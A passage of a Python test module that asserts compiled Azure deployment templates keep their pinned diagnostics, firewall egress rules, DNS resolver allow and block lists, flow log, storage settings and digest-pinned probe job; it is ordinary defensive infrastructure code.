    ("Microsoft.App/managedEnvironments", SANDBOX_ENV): (SANDBOX_WORKSPACE, EXPECTED_LOG_CATEGORIES, None),
    ("Microsoft.Network/azureFirewalls", FIREWALL_NAME): (EGRESS_WORKSPACE, FIREWALL_LOG_CATEGORIES, "Dedicated"),
    ("Microsoft.Network/dnsResolverPolicies", DNS_POLICY): (EGRESS_WORKSPACE, DNS_LOG_CATEGORIES, "Dedicated"),
}


def _check_diag_logs(logs: list[dict], *, resolved: bool, categories: tuple[str, ...] = EXPECTED_LOG_CATEGORIES) -> None:
    """Exactly the expected log categories, each enabled; nothing else (no category groups).
    Resolved payloads may carry empty defaults and a retention policy (not a sink)."""
    got: dict[str, object] = {}
    for entry in logs:
        for key, value in entry.items():
            if key in ("category", "enabled") or (resolved and (key == "retentionPolicy" or not value)):
                continue
            raise AssertionError(f"diagnostic log categories drifted: entry sets {key}={value!r}")
        assert entry.get("category") not in got, f"diagnostic log categories drifted: duplicate {entry}"
        got[entry.get("category")] = entry.get("enabled")
    assert got == dict.fromkeys(categories, True), f"diagnostic log categories drifted: {got}"


def _check_diagnostics(main: dict) -> None:
    """Exactly the DIAG_TARGETS diagnostic settings: each on its pinned resource (declared in the
    same module), to its pinned workspace only, exactly its categories enabled (the firewall's as
    resource-specific tables), and no other sink (storage, event hub, partner, metrics)."""
    diags = _tree_all(main, "Microsoft.Insights/diagnosticSettings")
    covered = []
    for diag, tpl, deployment in diags:
        on = [r for r in _resources(tpl) if not r.get("existing")
              and diag.get("scope") == f"[format('{r['type']}/{{0}}', {_expr(r['name'])})]"]
        assert len(on) == 1, f"diagnostic setting is not on a pinned resource: {diag.get('scope')}"
        target = (on[0]["type"], _passed_literal(deployment, on[0]["name"]))
        assert target in DIAG_TARGETS, f"diagnostic setting is not on a pinned resource: {target}"
        covered.append(target)
        workspace, categories, destination = DIAG_TARGETS[target]
        p = diag["properties"]
        want_keys = {"workspaceId", "logs"} | ({"logAnalyticsDestinationType"} if destination else set())
        assert set(p) == want_keys, f"diagnostic setting sinks drifted: {target[1]}: {sorted(p)}"
        assert p.get("logAnalyticsDestinationType") == destination, (
            f"diagnostic setting destination type drifted: {target[1]}: {p.get('logAnalyticsDestinationType')!r}")
        _check_diag_logs(p["logs"], resolved=False, categories=categories)

        # workspaceId is the parameter main wires from the logs module's workspace id output.
        assert p["workspaceId"] == "[parameters('logAnalyticsWorkspaceId')]", p["workspaceId"]
        passed = deployment["properties"]["parameters"]["logAnalyticsWorkspaceId"]["value"]
        try:
            source, output = _module_output(main, passed)
        except AssertionError:
            raise AssertionError(f"diagnostic workspace is not wired from a module output: {passed}") from None
        law_tpl = _nested(source)
        law = _one(law_tpl, "Microsoft.OperationalInsights/workspaces")
        assert law_tpl["outputs"][output]["value"] == (
            f"[resourceId('Microsoft.OperationalInsights/workspaces', {_expr(law['name'])})]"), (
            f"diagnostic workspace output is not the workspace id: {law_tpl['outputs'][output]}")
        got = _passed_literal(source, law["name"])
        assert got == workspace, f"diagnostic setting of {target[1]} sends to {got}, not {workspace}"
    assert sorted(covered) == sorted(DIAG_TARGETS), f"diagnostic settings do not cover each pinned resource once: {covered}"


# ---- WI#16: routes, firewall, DNS resolver policy, flow log, probe job


def _arm_eval(value, variables: dict, parameters: dict):
    """A compiled ARM value that uses only literals, lists, variables(), parameters(), format() and
    concat(), evaluated; any other expression is an AssertionError (the contract cannot see
    through it, so it must not be trusted)."""
    if isinstance(value, list):
        return [_arm_eval(v, variables, parameters) for v in value]
    if not (isinstance(value, str) and value.startswith("[") and value.endswith("]")):
        return value
    expr, pos = value[1:-1], 0

    def skip() -> None:
        nonlocal pos
        while pos < len(expr) and expr[pos] == " ":
            pos += 1

    def parse():
        nonlocal pos
        skip()
        if expr.startswith("'", pos):
            out, pos = [], pos + 1
            while True:
                assert pos < len(expr), f"unresolvable expression: {value}"
                if expr[pos] == "'":
                    if expr.startswith("''", pos):
                        out.append("'")
                        pos += 2
                        continue
                    pos += 1
                    return "".join(out)
                out.append(expr[pos])
                pos += 1
        m = re.match(r"(variables|parameters|format|concat|createArray)\(", expr[pos:])
        assert m, f"unresolvable expression: {value}"
        pos += m.end()
        args = []
        while True:
            skip()
            if expr.startswith(")", pos):
                pos += 1
                break
            args.append(parse())
            skip()
            if expr.startswith(",", pos):
                pos += 1
        fn = m.group(1)
        if fn in ("variables", "parameters"):
            source = variables if fn == "variables" else parameters
            assert len(args) == 1 and args[0] in source, f"unresolvable expression: {value}"
            return _arm_eval(source[args[0]], variables, parameters) if fn == "variables" else source[args[0]]
        if fn == "format":
            # AB#36 (R-LOW-5): only plain `{n}` placeholders naming a passed string or integer.
            # An index past the arguments, a format item (`{0:N}`, `{0,5}`), a `{{` escape or a
            # stray brace is an expression this evaluator would get wrong, so it fails closed.
            # The index is ASCII digits only (fix round 2, S4): `\d` and int() also take `{٠}`
            # or `{０}`, which .NET's composite formatting rejects.
            assert args and isinstance(args[0], str), f"unresolvable expression: {value}"
            out = []
            for i, piece in enumerate(re.split(r"(\{[0-9]+\})", args[0])):
                if i % 2 == 0:
                    assert "{" not in piece and "}" not in piece, f"unresolvable expression: {value}"
                    out.append(piece)
                    continue
                n = 1 + int(piece[1:-1])
                assert n < len(args), f"unresolvable expression: {value}"
                arg = args[n]
                assert isinstance(arg, str) or (isinstance(arg, int) and not isinstance(arg, bool)), (
                    f"unresolvable expression: {value}")
                out.append(str(arg))
            return "".join(out)
        if fn == "createArray":
            return args
        if all(isinstance(a, list) for a in args):
            return [x for a in args for x in a]
        assert all(isinstance(a, str) for a in args), f"unresolvable expression: {value}"
        return "".join(args)

    result = parse()
    assert pos == len(expr), f"unresolvable expression: {value}"
    return result


def _route_tables_by_name(main: dict) -> dict[str, tuple[dict, dict, dict | None]]:
    """{resolved route table name: (route table, its template, its deployment)}."""
    tables = {}
    for rt, tpl, deployment in _tree_all(main, "Microsoft.Network/routeTables"):
        name = _passed_literal(deployment, rt["name"]) if deployment else rt["name"]
        assert name not in tables, f"duplicate route table name: {name}"
        tables[name] = (rt, tpl, deployment)
    return tables


# The compiled expressions each route placeholder stands for inside the network module.
COMPILED_ROUTE_SUBST = {
    "<firewall-ip>": "[parameters('firewallPrivateIp')]",
    **{f"{k}/32": f"[format('{{0}}/32', {_expr(v)})]" for k, v in COMPILED_NSG_SUBST.items() if k.endswith("-ip>")},
}


def _route_spec(routes: list[dict], where: str) -> dict[str, tuple]:
    """{route name: (address prefix, next hop type, next hop IP or None)}; nothing else on a route."""
    got: dict[str, tuple] = {}
    for route in routes:
        assert set(route) <= {"name", "properties", "id", "etag", "type"}, f"{where} route drifted: {sorted(route)}"
        rp = route.get("properties") or {}
        extra = {k for k, v in rp.items() if k not in ("addressPrefix", "nextHopType", "nextHopIpAddress") and v
                 and k not in ("provisioningState", "hasBgpOverride")}
        assert not extra, f"{where} route {route.get('name')} sets {sorted(extra)}"
        assert route.get("name") not in got, f"{where}: duplicate route {route.get('name')}"
        got[route.get("name")] = (rp.get("addressPrefix"), rp.get("nextHopType"), rp.get("nextHopIpAddress"))
    return got


def _check_routes(main: dict) -> None:
    """One route table per ACA subnet (bound by _check_network), declared with the VNet: gateway
    (BGP) route propagation off and exactly the pinned routes, 0.0.0.0/0 to the firewall's private
    IP and /32 VnetLocal routes to that subnet's own registry endpoint IPs, nothing else. The next
    hop is main's one derivation of the firewall IP, passed unchanged to the network and firewall
    modules (whose output guard fails the deployment if the firewall got another address)."""
    tables = _route_tables_by_name(main)
    assert set(tables) == set(EXPECTED_ROUTES), f"route tables drifted: {sorted(tables)}"
    _, vnet_tpl, network = _tree_one(main, "Microsoft.Network/virtualNetworks")
    for name, (rt, tpl, _) in tables.items():
        assert tpl is vnet_tpl, f"route table {name} is not declared with the VNet"
        p = rt["properties"]
        assert set(p) == {"disableBgpRoutePropagation", "routes"}, f"route table {name} properties drifted: {sorted(p)}"
        assert p["disableBgpRoutePropagation"] is True, f"route table {name} propagates gateway routes"
        want = {r: tuple(COMPILED_ROUTE_SUBST.get(v, v) for v in spec) for r, spec in EXPECTED_ROUTES[name].items()}
        got = _route_spec(p["routes"], name)
        assert got == want, f"route table {name} routes drifted: {got}"
    got = main.get("variables", {}).get("firewallPrivateIp")
    assert got == EXPECTED_FIREWALL_PRIVATE_IP_VAR, f"firewall private IP drifted: {got}"
    passed = network["properties"]["parameters"].get("firewallPrivateIp", {}).get("value")
    assert passed == "[variables('firewallPrivateIp')]", f"network firewallPrivateIp is not main's: {passed}"


def _firewall_rules(groups: dict[str, dict], resolve) -> dict:
    """Rule collection groups ({group name: properties}) in the EXPECTED_FIREWALL_RULES shape.
    Only application rules in filter collections; `resolve` maps a source address or FQDN list
    to its pinned form. Read-back defaults (empty lists, false flags) are tolerated."""
    out = {}
    for gname, gp in groups.items():
        extra = {k for k, v in gp.items() if k not in ("priority", "ruleCollections") and v
                 and k not in ("provisioningState", "size")}
        assert not extra, f"firewall rule collection group {gname} sets {sorted(extra)}"
        colls = {}
        for coll in gp.get("ruleCollections") or []:
            assert coll.get("ruleCollectionType") == "FirewallPolicyFilterRuleCollection", (
                f"firewall rule collection {coll.get('name')} is not a filter collection: {coll.get('ruleCollectionType')}")
            assert not {k for k, v in coll.items() if v and k not in (
                "ruleCollectionType", "name", "priority", "action", "rules")}, f"firewall rule collection drifted: {coll}"
            rules = {}
            for rule in coll.get("rules") or []:
                assert rule.get("ruleType") == "ApplicationRule", (
                    f"firewall rule {rule.get('name')} is not an application rule: {rule.get('ruleType')}")
                extra = {k for k, v in rule.items() if v and k not in (
                    "ruleType", "name", "sourceAddresses", "protocols", "targetFqdns")}
                assert not extra, f"firewall rule {rule.get('name')} sets {sorted(extra)}"
                protocols = tuple((x.get("protocolType"), x.get("port")) for x in rule.get("protocols") or [])
                rules[rule.get("name")] = (tuple(resolve(rule.get("sourceAddresses") or [])), protocols,
                                           tuple(resolve(rule.get("targetFqdns") or [])))
            colls[coll.get("name")] = (coll.get("priority"), (coll.get("action") or {}).get("type"), rules)
        out[gname] = (gp.get("priority"), colls)
    return out


def _check_firewall_fqdns(rules: dict) -> None:
    """No Allow rule may target every FQDN, or a wildcard over a zone others can create names in
    (checked ahead of the exact rule set, so it holds even if that set is re-pinned)."""
    for _, colls in rules.values():
        for cname, (_, action, crules) in colls.items():
            if action != "Allow":
                continue
            for rname, (_, _, fqdns) in crules.items():
                for fqdn in fqdns:
                    assert fqdn != "*", f"firewall allow rule {rname} targets every FQDN"
                    if not fqdn.startswith("*."):
                        continue
                    base = fqdn[2:].lower()
                    for zone in CUSTOMER_NAMEABLE_ZONES:
                        assert not (base == zone or base.endswith("." + zone) or zone.endswith("." + base)), (
                            f"wildcard FQDN over a customer-nameable zone: {fqdn} ({rname}, zone {zone})")


def _check_firewall(main: dict) -> None:
    """Azure Firewall Basic, declared in one module with its policy, its two rule collection groups,
    its two public IPs and its diagnostic setting, and nothing else. The public IPs are the only
    ones in the tree, and each is on one of the firewall's IP configurations, the data plane on
    AzureFirewallSubnet and management on AzureFirewallManagementSubnet (wired by name). The
    policy is Basic with threat intelligence in alert mode; its rules are exactly the pinned
    application rules per source subnet, then the deny-all group, created in order and before the
    firewall. The routes' next hop is guarded by the module's `privateIp` output."""
    fws = _tree_all(main, "Microsoft.Network/azureFirewalls")
    assert len(fws) == 1, f"expected one firewall in the tree, got {len(fws)}"
    fw, tpl, deployment = fws[0]
    assert deployment is not None and _passed_literal(deployment, fw["name"]) == FIREWALL_NAME, (
        f"firewall name drifted: {fw['name']}")
    passed = {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()}
    symbols = {id(r): k for k, r in tpl["resources"].items()} if isinstance(tpl["resources"], dict) else {}

    # Public IPs: exactly two in the whole tree, both here, one on each firewall IP configuration.
    pips = _tree_all(main, "Microsoft.Network/publicIPAddresses")
    assert len(pips) == 2 and all(t is tpl for _, t, _ in pips), (
        f"public IPs drifted: {[(r['name'], t is tpl) for r, t, _ in pips]}")
    pip_ids = {f"[resourceId('Microsoft.Network/publicIPAddresses', {_expr(r['name'])})]" for r, _, _ in pips}
    for pip, _, _ in pips:
        assert (pip.get("sku"), pip.get("properties")) == EXPECTED_PUBLIC_IP, f"public IP drifted: {pip['name']}"
    p = fw["properties"]
    assert set(p) == {"sku", "firewallPolicy", "ipConfigurations", "managementIpConfiguration"}, (
        f"firewall properties drifted: {sorted(p)}")
    assert p["sku"] == {"name": "AZFW_VNet", "tier": "Basic"}, f"firewall SKU drifted: {p['sku']}"
    ipcs = p["ipConfigurations"]
    assert len(ipcs) == 1, f"firewall IP configurations drifted: {ipcs}"
    configs = {"data": (ipcs[0], "firewallSubnetId", FW_SUBNET_NAME),
               "management": (p["managementIpConfiguration"], "firewallManagementSubnetId", FW_MGMT_SUBNET_NAME)}
    attached = set()
    for role, (ipc, param, subnet) in configs.items():
        assert set(ipc) == {"name", "properties"} and set(ipc["properties"]) == {"subnet", "publicIPAddress"}, (
            f"firewall {role} IP configuration drifted: {ipc}")
        assert ipc["properties"]["subnet"] == {"id": f"[parameters('{param}')]"}, (
            f"firewall {role} subnet drifted: {ipc['properties']['subnet']}")
        _check_subnet_wiring(main, passed.get(param, ""), subnet, f"firewall {role}")
        attached.add(ipc["properties"]["publicIPAddress"].get("id"))
    assert attached == pip_ids, f"public IP not attached to the firewall: {sorted(pip_ids - attached)} {sorted(attached)}"

    # Policy and rules.
    (policy,) = [r for r in _resources(tpl) if r["type"] == "Microsoft.Network/firewallPolicies"]
    assert p["firewallPolicy"] == {"id": f"[resourceId('Microsoft.Network/firewallPolicies', {_expr(policy['name'])})]"}, (
        f"firewall policy drifted: {p['firewallPolicy']}")
    assert _passed_literal(deployment, policy["name"]) == FIREWALL_POLICY, f"firewall policy name drifted: {policy['name']}"
    assert policy["properties"] == EXPECTED_FIREWALL_POLICY_PROPERTIES, f"firewall policy drifted: {policy['properties']}"
    params = {"infraSubnetPrefix": "<infra>", "sandboxSubnetPrefix": "<sandbox>", "buildSubnetPrefix": "<build>",
              "policyName": FIREWALL_POLICY}
    variables = {**tpl.get("variables", {}), "entraLoginHost": ENTRA_LOGIN_HOST}
    assert tpl.get("variables", {}).get("entraLoginHost") == ENTRA_LOGIN_HOST_EXPR, (
        f"Entra login host drifted: {tpl.get('variables', {}).get('entraLoginHost')}")
    groups = {}
    for rcg in [r for r in _resources(tpl) if r["type"] == "Microsoft.Network/firewallPolicies/ruleCollectionGroups"]:
        policy_name, _, gname = _arm_eval(rcg["name"], variables, params).partition("/")
        assert policy_name == FIREWALL_POLICY, f"rule collection group is not on the policy: {rcg['name']}"
        assert set(rcg) <= {"type", "apiVersion", "name", "properties", "dependsOn"}, f"rule collection group drifted: {gname}"
        groups[gname] = rcg
    rules = _firewall_rules({g: r["properties"] for g, r in groups.items()}, lambda v: _arm_eval(v, variables, params))
    _check_firewall_fqdns(rules)
    assert set(rules) == set(EXPECTED_FIREWALL_RULES), f"firewall rule collection groups drifted: {sorted(rules)}"
    for gname, want in EXPECTED_FIREWALL_RULES.items():
        assert rules[gname] == want, f"firewall rules drifted: {gname}: {rules[gname]}"
    # Order: the build group after the platform group, the deny-all group after both, the firewall
    # after all three (one rule collection group at a time).
    assert symbols.get(id(groups["rcg-platform"])) in groups["rcg-build"].get("dependsOn", []), (
        "build rule collection group is not ordered after the platform group")
    assert {symbols.get(id(groups[g])) for g in ("rcg-platform", "rcg-build")} <= set(
        groups["rcg-deny-all"].get("dependsOn", [])), "deny-all rule collection group is not ordered after the others"
    assert {symbols.get(id(g)) for g in groups.values()} <= set(fw.get("dependsOn", [])), (
        f"firewall is not ordered after its rule collection groups: {fw.get('dependsOn')}")

    # Sources and next hop: main's prefixes and its one firewall IP, unchanged.
    for name in ("infraSubnetPrefix", "sandboxSubnetPrefix", "buildSubnetPrefix"):
        assert passed.get(name) == f"[parameters('{name}')]", f"firewall {name} is not main's parameter: {passed.get(name)}"
    assert passed.get("expectedPrivateIp") == "[variables('firewallPrivateIp')]", (
        f"firewall expectedPrivateIp is not main's: {passed.get('expectedPrivateIp')}")
    guard = tpl.get("outputs", {}).get("privateIp", {}).get("value")
    assert guard == EXPECTED_FIREWALL_IP_GUARD, f"firewall private IP guard drifted: {guard}"
    types = sorted(r["type"] for r in _resources(tpl))
    assert types == FIREWALL_MODULE_TYPES, f"firewall module drifted: {types}"


def _check_dns_parent_rule(domains) -> None:
    """The WI#19 record's parent rule: every allowlist entry is an exact name, never a zone others
    can create names in nor a parent of one (an entry covers its whole subtree), except the stated
    privatelink.azurecr.io exception. Checked ahead of the exact allowlist."""
    for domain in domains:
        name = domain.rstrip(".").lower()
        assert name and "*" not in name and "." in name, f"DNS allowlist entry is not an exact name: {domain!r}"
        if name in DNS_STATED_EXCEPTIONS:
            continue
        for zone in CUSTOMER_NAMEABLE_ZONES:
            assert not (zone == name or zone.endswith("." + name)), (
                f"DNS allowlist entry {domain!r} is or contains the customer-nameable zone {zone}")


def _check_dns_rule_actions(rules: dict[str, tuple]) -> None:
    """Every rule enabled, none Alert, and `.` Block at the lowest priority (checked ahead of the
    exact rule set): Alert permits the query, so `.` must never be Alert or Allow."""
    for name, (priority, action, _, state, domains) in rules.items():
        if "." in domains:
            assert action == "Block", f"'.' is not Block: {action} ({name})"
            assert priority == max(r[0] for r in rules.values()), f"'.' is not the lowest-priority rule: {name}"
        assert state == "Enabled", f"DNS rule {name} is not enabled: {state}"
        assert action in ("Allow", "Block"), f"DNS rule {name} is {action}"
    assert any("." in r[4] and r[1] == "Block" for r in rules.values()), "no rule blocks '.'"


def _check_dns_policy(main: dict) -> None:
    """The VNet's DNS resolver policy: one policy, declared in one module with its allow and
    block-all lists, their rules, one VNet link to the PoC VNet and its diagnostic setting; plus
    the gateway entry (list and rule) the gateway DNS module adds to that same policy. Rules are
    exactly EXPECTED_DNS_RULES, all enabled, none Alert, `.` Block at 65000; the allowlist is
    exactly EXPECTED_DNS_ALLOWLIST under the parent rule. The link is created after the rules, the
    module after the registries' module, and both environments after the module."""
    policies = _tree_all(main, "Microsoft.Network/dnsResolverPolicies")
    assert len(policies) == 1, f"expected one DNS resolver policy in the tree, got {len(policies)}"
    policy, tpl, deployment = policies[0]
    assert deployment is not None and _passed_literal(deployment, policy["name"]) == DNS_POLICY, (
        f"DNS policy name drifted: {policy['name']}")
    assert policy.get("properties") in ({}, None), f"DNS policy properties drifted: {policy.get('properties')}"
    passed = {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()}
    symbols = {id(r): k for k, r in tpl["resources"].items()} if isinstance(tpl["resources"], dict) else {}

    # The registries' names, as main passes them to the registries' module.
    for param, role in (("gatewayRegistryName", "gateway"), ("sandboxRegistryName", "sandbox")):
        assert passed.get(param) == REGISTRIES[role][1], f"DNS policy {param} is not the registry's name: {passed.get(param)}"
    assert tpl.get("variables", {}).get("entraLoginHost") == ENTRA_LOGIN_HOST_EXPR, (
        f"Entra login host drifted: {tpl.get('variables', {}).get('entraLoginHost')}")
    variables = {**tpl.get("variables", {}), "entraLoginHost": ENTRA_LOGIN_HOST}
    params = {"name": DNS_POLICY, "gatewayRegistryName": "<gateway-registry>", "sandboxRegistryName": "<sandbox-registry>"}

    # Domain lists, by literal name, anywhere in the tree.
    lists: dict[str, list] = {}
    for dl, dl_tpl, _ in _tree_all(main, "Microsoft.Network/dnsResolverDomainLists"):
        assert dl["name"] not in lists, f"duplicate DNS domain list: {dl['name']}"
        assert set(dl["properties"]) == {"domains"}, f"DNS domain list drifted: {dl['name']}: {sorted(dl['properties'])}"
        lists[dl["name"]] = (dl, dl_tpl)

    # Rules: those on the declared policy, and the gateway module's rule on the existing reference
    # to it (whose name must be wired from this module's name output).
    rules: dict[str, tuple] = {}
    for rule, r_tpl, r_dep in _tree_all(main, "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules"):
        if r_tpl is tpl:
            r_params = params
        else:
            (ref,) = [r for r in _resources(r_tpl) if r.get("existing") and r["type"] == "Microsoft.Network/dnsResolverPolicies"]
            m = re.fullmatch(r"\[parameters\('(\w+)'\)\]", ref["name"])
            wired = r_dep["properties"]["parameters"].get(m.group(1) if m else "", {}).get("value", "")
            source, output = _module_output(main, wired)
            assert source is deployment and tpl["outputs"][output]["value"] == "[parameters('name')]", (
                f"DNS rule {rule['name']} is not on the PoC policy: {wired}")
            r_params = {m.group(1): DNS_POLICY}
        policy_name, _, rname = _arm_eval(rule["name"], {}, r_params).partition("/")
        assert policy_name == DNS_POLICY, f"DNS rule {rule['name']} is not on the PoC policy"
        rp = rule["properties"]
        assert set(rp) == {"priority", "action", "dnsResolverDomainLists", "dnsSecurityRuleState"}, (
            f"DNS rule {rname} drifted: {sorted(rp)}")
        refs = [x.get("id") for x in rp["dnsResolverDomainLists"]]
        m = [re.fullmatch(r"\[resourceId\('Microsoft\.Network/dnsResolverDomainLists', '([\w-]+)'\)\]", x or "") for x in refs]
        assert len(m) == 1 and m[0] and m[0].group(1) in lists and lists[m[0].group(1)][1] is r_tpl, (
            f"DNS rule {rname} domain lists drifted: {refs}")
        list_name = m[0].group(1)
        domains = lists[list_name][0]["properties"]["domains"]
        rules[rname] = (rp["priority"], (rp["action"] or {}).get("actionType"), list_name, rp["dnsSecurityRuleState"],
                        domains)
        assert set(rp["action"] or {}) == {"actionType"}, f"DNS rule {rname} action drifted: {rp['action']}"
    _check_dns_rule_actions(rules)
    assert {k: v[:3] for k, v in rules.items()} == EXPECTED_DNS_RULES, f"DNS rules drifted: { {k: v[:3] for k, v in rules.items()} }"
    assert set(lists) == {v[2] for v in EXPECTED_DNS_RULES.values()}, f"DNS domain lists drifted: {sorted(lists)}"

    # The lists' contents.
    allow = [d.replace(_const("location"), "<location>") for d in
             _arm_eval(lists["dnsdl-fap-allow"][0]["properties"]["domains"], variables, params)]
    _check_dns_parent_rule(allow)
    assert tuple(allow) == EXPECTED_DNS_ALLOWLIST, f"DNS allowlist drifted: {allow}"
    assert tuple(lists["dnsdl-fap-block-all"][0]["properties"]["domains"]) == DNS_BLOCK_ALL, (
        f"DNS block-all list drifted: {lists['dnsdl-fap-block-all'][0]['properties']['domains']}")
    gw_list, gw_tpl = lists["dnsdl-fap-gateway"]
    assert gw_list["properties"]["domains"] == ["[format('{0}.', parameters('zoneName'))]"], (
        f"DNS gateway list drifted: {gw_list['properties']['domains']}")
    (zone,) = [r for r in _resources(gw_tpl) if r["type"] == GATEWAY_DNS_TYPES["zone"]]
    assert zone["name"] == "[parameters('zoneName')]", "DNS gateway list is not the gateway DNS zone's name"

    # One VNet link, to the PoC VNet, created after the rules.
    links = _tree_all(main, "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks")
    assert len(links) == 1 and links[0][1] is tpl, f"DNS policy has {len(links)} VNet links"
    link = links[0][0]
    assert link["name"] == f"[format('{{0}}/{{1}}', {_expr(policy['name'])}, 'vnet-link')]", f"DNS link drifted: {link['name']}"
    assert link["properties"] == {"virtualNetwork": {"id": "[parameters('vnetId')]"}}, f"DNS link drifted: {link['properties']}"
    _check_vnet_wiring(main, passed.get("vnetId", ""), "DNS policy")
    rule_symbols = {symbols.get(id(r)) for r, t, _ in _tree_all(main, "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules")
                    if t is tpl}
    assert None not in rule_symbols and rule_symbols <= set(link.get("dependsOn", [])), (
        f"DNS policy link is not ordered after its rules: {link.get('dependsOn')}")

    # Ordering in main: after the registries' module (VNet links), before both environments.
    main_symbols = {id(r): k for k, r in main["resources"].items()}
    dns_symbol, fw_symbol = main_symbols[id(deployment)], main_symbols[id(_tree_one(main, "Microsoft.Network/azureFirewalls")[2])]
    acr_symbol = main_symbols[id(_registries(main)["gateway"][2])]
    assert acr_symbol in deployment.get("dependsOn", []), "DNS policy module is not ordered after the registries' module"
    for name, (_, _, env_dep) in _environments(main).items():
        for symbol, what in ((dns_symbol, "the DNS policy"), (fw_symbol, "the firewall")):
            assert symbol in env_dep.get("dependsOn", []), f"environment {name} is not ordered after {what}"
    types = sorted(r["type"] for r in _resources(tpl))
    assert types == DNS_POLICY_MODULE_TYPES, f"DNS policy module drifted: {types}"


def _check_flow_logs(main: dict) -> None:
    """One VNet flow log, on snet-aca-sandbox (wired by name), after the DNS policy and firewall
    modules, the only resource of its module, a child of the subscription's existing Network
    Watcher (NetworkWatcher_<region>; the module's resource group is _check_placement's),
    writing to the PoC's one storage account (wired from its module's id output): enabled, JSON
    v2, 30-day retention, no traffic analytics. The storage account is pinned exactly: no shared
    key, network ACL deny with the trusted-service bypass only, TLS 1.2, HTTPS only, no
    anonymous blob access, no cross-tenant replication."""
    fls = _tree_all(main, "Microsoft.Network/networkWatchers/flowLogs")
    assert len(fls) == 1, f"expected one flow log in the tree, got {len(fls)}"
    fl, tpl, deployment = fls[0]
    passed = {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()}
    (watcher,) = [r for r in _resources(tpl) if r.get("existing")]
    assert watcher == {"existing": True, "type": "Microsoft.Network/networkWatchers", "apiVersion": "2024-05-01",
                       "name": "[variables('networkWatcherName')]"}, f"Network Watcher reference drifted: {watcher}"
    assert tpl.get("variables", {}).get("networkWatcherName") == "[format('NetworkWatcher_{0}', variables('location'))]", (
        f"Network Watcher name drifted: {tpl.get('variables', {}).get('networkWatcherName')}")
    assert _const("networkWatcherName") == "NetworkWatcher_${location}", "Network Watcher name constant drifted"
    assert fl["name"] == "[format('{0}/{1}', variables('networkWatcherName'), parameters('name'))]", (
        f"flow log is not on the Network Watcher: {fl['name']}")
    assert passed.get("name") == FLOW_LOG_NAME, f"flow log name drifted: {passed.get('name')}"
    assert fl["properties"] == EXPECTED_FLOW_LOG_PROPERTIES, f"flow log drifted: {fl['properties']}"
    retention = tpl["parameters"].get("retentionDays", {})
    assert retention.get("defaultValue") == FLOW_LOG_RETENTION_DAYS and "retentionDays" not in passed, (
        f"flow log retention drifted: {retention} {passed.get('retentionDays')}")
    _check_subnet_wiring(main, passed.get("targetSubnetId", ""), SANDBOX_SUBNET_NAME, "flow log")
    # Ordering: after the DNS policy module (its VNet link follows the registry zone's link) and
    # the firewall (the last subnet join), so the flow log does not race those VNet operations.
    # The gateway DNS zone's link comes later and is not ordered against the flow log.
    main_symbols = {id(r): k for k, r in main["resources"].items()}
    for rtype, what in (("Microsoft.Network/dnsResolverPolicies", "the DNS policy"),
                        ("Microsoft.Network/azureFirewalls", "the firewall")):
        symbol = main_symbols[id(_tree_one(main, rtype)[2])]
        assert symbol in deployment.get("dependsOn", []), f"flow log is not ordered after {what}"

    stores = _tree_all(main, "Microsoft.Storage/storageAccounts")
    assert len(stores) == 1, f"expected one storage account in the tree, got {len(stores)}"
    st, st_tpl, st_dep = stores[0]
    assert [r["type"] for r in _resources(st_tpl)] == ["Microsoft.Storage/storageAccounts"], "flow-log storage module drifted"
    assert (st.get("kind"), st.get("sku"), st.get("properties")) == EXPECTED_STORAGE, (
        f"flow-log storage drifted: {st.get('kind')} {st.get('sku')} {st.get('properties')}")
    try:
        source, output = _module_output(main, passed.get("storageAccountId", ""))
    except AssertionError:
        raise AssertionError(f"flow log storage is not wired from the storage module: {passed.get('storageAccountId')}") from None
    want = f"[resourceId('Microsoft.Storage/storageAccounts', {_expr(st['name'])})]"
    assert source is st_dep and st_tpl.get("outputs", {}).get(output, {}).get("value") == want, (
        f"flow log storage is not the PoC storage account: {output}")


def _check_probe_job(main: dict) -> None:
    """Exactly one job definition, the probe job: alone in its module, in the sandbox environment
    (wired from that environment module's id output), no identity, the image pinned by digest to
    exactly PROBE_IMAGE, and exactly the pinned properties (no secrets, registries, volumes or
    ingress). Created after the gateway DNS module, so every DNS rule is in place first."""
    jobs = _tree_all(main, "Microsoft.App/jobs")
    assert len(jobs) == 1, f"job definitions drifted: {len(jobs)} (the probe job is the only one)"
    job, tpl, deployment = jobs[0]
    assert [r["type"] for r in _resources(tpl)] == ["Microsoft.App/jobs"], "probe job module drifted"
    assert _passed_literal(deployment, job["name"]) == PROBE_JOB, f"probe job name drifted: {job['name']}"
    assert "identity" not in job, f"probe job carries an identity: {job.get('identity')}"
    props = copy.deepcopy(job.get("properties") or {})
    containers = (props.get("template") or {}).get("containers") or [{}]
    image = _arm_eval(containers[0].get("image", ""), tpl.get("variables", {}), {})
    assert re.fullmatch(r"[^@\s]+@sha256:[0-9a-f]{64}", str(image)), f"probe job image is not pinned by digest: {image}"
    assert image == PROBE_IMAGE, f"probe job image drifted: {image}"
    containers[0]["image"] = image
    assert props == EXPECTED_PROBE_JOB_PROPERTIES, f"probe job drifted: {props}"
    env = _app_environment(main, job, tpl, deployment)
    assert env == SANDBOX_ENV, f"probe job is not in the sandbox environment: {env}"
    gw_dns = _tree_one(main, GATEWAY_DNS_TYPES["wildcard"])[2]
    gw_symbol = next(k for k, r in main["resources"].items() if r is gw_dns)
    assert gw_symbol in deployment.get("dependsOn", []), "probe job is not ordered after the gateway DNS module"


# ---- WI#27: the push host and the image allowlist


def _check_cloud_init(custom_data: str) -> None:
    """The push host's customData (fix round 1, S-M1): base64 of exactly the pinned cloud-init."""
    try:
        text = base64.b64decode(custom_data, validate=True).decode()
    except (ValueError, UnicodeDecodeError):
        raise AssertionError(f"push host customData is not base64 text: {custom_data[:40]!r}") from None
    assert text.startswith(PUSH_HOST_CLOUD_INIT_HEADER), f"push host cloud-init has no cloud-config header: {text[:40]!r}"
    for line in PUSH_HOST_CLOUD_INIT_REQUIRED:
        assert line in text, f"push host cloud-init drifted: missing {line!r}"
    for bad in PUSH_HOST_CLOUD_INIT_FORBIDDEN:
        assert bad not in text, f"push host cloud-init drifted: contains {bad!r}"
    pos = 0
    for line in PUSH_HOST_CLOUD_INIT_RUNCMD_ORDER:
        found = text.find(line, pos)
